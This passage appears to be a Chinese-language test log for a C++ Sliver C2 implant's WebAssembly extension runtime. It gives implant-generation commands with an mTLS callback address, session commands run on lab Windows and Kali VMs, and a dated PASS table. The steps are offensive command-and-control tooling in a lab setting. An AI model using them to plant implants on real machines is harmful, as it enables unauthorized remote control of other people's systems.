| 本机 fixtures | `implant-cpp\tests\fixtures\wasi-hello.wasm`、`wasi-cat.wasm`、`wasi-ls.wasm`、**`wasi-memfs.wasm`**（新增 P-D1 fixture） |
| 目标机 | Windows VM（192.168.109.154）与/或 Kali（192.168.109.142），只需放生成的 implant 并运行；不用拷其它文件 |
| ext-hello | `D:/GOPATH/src/C2/sliver/output/ext-hello`（既有扩展目录，用于 extensions 回归） |

> 说明：`generate-cpp` 对所有目标统一传 `-DSLIVER_ENABLE_WASM_EXT=ON`（`server/cppbuild/cppbuild.go`），C 构建会带上 wasm3 + `ext_run.c`；若看到 `exec-wasm: this build has no extension runtime (SLIVER_ENABLE_WASM_EXT=OFF)` 说明生成链路没走 `generate-cpp` 的配置。

#### 69.6.2 步骤 A：基础回归（对照 `104 §56.6.2`，Windows 与 Linux 各一遍）

**A1. 生成植入体（本机 console）**

Windows：
```text
generate-cpp --mtls 192.168.109.1 --os windows --arch amd64 --format exe --toolchain mingw --save D:/GOPATH/src/C2/sliver/output/
```
Linux：
```text
generate-cpp --mtls 192.168.109.1 --os linux --arch amd64 --save D:/GOPATH/src/C2/sliver/output/
```
- 期望：控制台打印的 `source : …implant-cpp @ 2c0d292…`（或更新的子模块提交）；保存路径在 `output/`。
- 在目标机运行生成物（先清掉旧 implant 进程）；`sessions` 看到对应会话后 `use <会话ID>`。

**A2. `wasm ls`（新会话应为空）**
```text
wasm ls
```
- 期望：`No wasm extensions registered`。

**A3. 注册 + 执行 hello（本机 fixture）**
```text
wasm D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-hello.wasm
```
- 期望：`Registering wasm extension '…wasi-hello.wasm' ...` → `Executed wasm extension 'wasi-hello.wasm' successfully` → 输出 `hello`。
- 再 `wasm ls`：应列出 `wasi-hello.wasm`。

**A4. memfs 读取回归（可选；`data.txt` 必须在操作者本机且内容非空，如 9 字节 `memfs-ok\n`）**
```text
wasm -f <本机 data.txt 路径> D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-cat.wasm
```
- 期望：`Added 1 file(s) to memfs` → `Executed … successfully` → 输出 `memfs-ok`（该路径在目标机上不存在时显示 `Added 0 files` 是预期，`-f` 永远读操作者本机文件）。

**A5. `extensions` 回归（安装/执行/删除/重新加载）**
```text
extensions install D:/GOPATH/src/C2/sliver/output/ext-hello
hello
extensions rm hello-ext
hello
extensions load D:/GOPATH/src/C2/sliver/output/ext-hello
hello
```
- 期望：`Added hello command: test wasm extension` → `Successfully executed hello` + `Got output: hello`；`rm` 后 `Extensions from hello-ext removed`、`hello` 命令消失；`load` 后 `hello` 再次可执行。
- 注：首次 install 无确认提示；`rm` 会确认 `y`。

**A6. 会话回归**：`ping` → `Pong <nonce>`；`whoami` / `ls` 正常。

#### 69.6.3 步骤 B：P-D1 层级语义验证（可直接用新 fixture 在真机跑）

`wasi-memfs.wasm` 可以像 hello 一样用 `wasm` 命令直接执行（本机 fixture 上传到植入体）：

```text
wasm D:/GOPATH/src/C2/sliver/implant-cpp/tests/fixtures/wasi-memfs.wasm
```

模块内部（固定动作）：
1. `path_create_directory("a")`、`"a/b"`、`"a/b/c"` —— 父目录存在，均成功；
2. `path_open("a/f1.txt", O_CREAT)` —— 在目录 `a` 下创建文件成功（目录存在）；
3. `path_open("a", O_DIRECTORY)` —— 以目录 fd 打开 `a`；
4. `fd_readdir(root)` 与 `fd_readdir(fd_a)` —— 各打印 84 字节原始 dirent（共 3 条记录：`a`；`b` 目录；`f1.txt` 文件）；
5. `path_create_directory("x/y")` —— 父目录 `x` 不存在，返回 `44 (ENOENT)`，存成 4 字节输出。

- 期望：控制台出现 `Executed wasm extension 'wasi-memfs.wasm' successfully`，**且没有** `exec-wasm: …` 错误行。
  stdout 是原始二进制（可能显示为乱码/不可见字符），属正常；判定以 `successfully` 与否为准。
- 如果输出 `exec-wasm: …`：把该整行 + 会话名 + 植入体生成时的 `@ sha` 发回即可定位（常见：旧植入体没有 P-D1 代码 → `x/y` 返回 0 或 readdir 结果不对）。

> 备注：`wasi-memfs.wasm` 的断言（根只列 `a`、目录 fd 列 `b`/`f1.txt`、缺父目录 ENOENT）已在本机 `ext_runner`（`104 §69.2`）逐条覆盖；真机跑它是确认整条 RPC/memfs 链路对新语义无回退。

#### 69.6.4 失败收集

- 控制台全文（含 `wasm` / `extensions` 输出，尤其 `exec-wasm:` 行）。
- 生成命令输出里的 `source : … @ <sha>`（证明植入体含 `2c0d292`）。
- 若 `wasm hello` 失败：`wasm ls` 输出 + 重新生成前后的对比。
- 若只差 P-D1 输出语义：贴 `wasm …wasi-memfs.wasm` 之后的控制台原文即可。

#### 69.6.5 通过判据与记录

- 通过：**A2–A3、A5–A6 全过（Windows 与 Linux 均跑一遍更佳）**；A4 可选；B 可选（建议跑）。
- 记录表（验收时填）：

| 平台 | 会话名 | 植入体 source sha | A2 | A3 | A4 | A5 | A6 | B（可选） |
|---|---|---|---|---|---|---|---|---|
| Windows |  |  |  |  |  |  |  |  |
| Linux |  |  |  |  |  |  |  |  |

### 69.7 P-D1 双端验收 PASS（2026-12-25 17:40）

用户用含 `2c0d292` 的源码重生成植入体，Windows 会话 `BIZARRE_WHALE`（87815a93）与 Linux 会话 `SHORT_GEOGRAPHY`（dd154f86）各跑一遍：

| 步骤 | 实测（两端一致） | 判定 |
|---|---|---|
| `wasm ls`（新会话） | `No wasm extensions registered` | PASS |
| `wasm …/wasi-hello.wasm` | `Registering …` → `Executed wasm extension 'wasi-hello.wasm' successfully` → 输出 `hello` | PASS |
| `wasm -f D:/…/output/data.txt …/wasi-cat.wasm` | `Added 1 file(s) to memfs` → `Executed … successfully` → 输出 `wasm running`（当前 data.txt 内容，非空） | PASS |
| `extensions install …/ext-hello` | `Installing extension 'hello-ext' (1.0.0) ...` → `Added hello command: test wasm extension` | PASS |
| `hello` | `Successfully executed hello` + `Got output: hello` | PASS |
| `extensions rm hello-ext` → `hello` | `Extensions from hello-ext removed`；`hello` → `unknown command "hello"` | PASS |
| `extensions load …/ext-hello` → `hello` | `Added hello command: …` → `Successfully executed hello` + `Got output: hello` | PASS |
| `ping` / `whoami` / `ls` | `Ping 230096 / Pong 230096`（Linux 509229）、`Logon ID: DESKTOP-MD1B0D6\Dokey` / `Logon ID: kali`、目录列表正常 | PASS |
| `wasm …/wasi-memfs.wasm` | `Registering …` → `Executed wasm extension 'wasi-memfs.wasm' successfully`；stdout 为原始 dirent 二进制（可见 `a`、`b`、`f1.txt` 片段）；无 `exec-wasm:` 错误行 | PASS |
| `wasm ls`（之后） | `wasi-hello.wasm (cached)`、`wasi-cat.wasm (cached)`、`wasi-memfs.wasm (cached)` | PASS |

**P-D1 结论：wasm memfs 层级目录双端 PASS**（本机门禁 69.2 + 真机 69.3 A/B 全部通过）。P-D3（wasm POSIX 覆盖）已于 69.5 核对关闭；Backlog 剩余 P-D2 / P-F1 / P-F2 / P-E1 / P-E3 等。
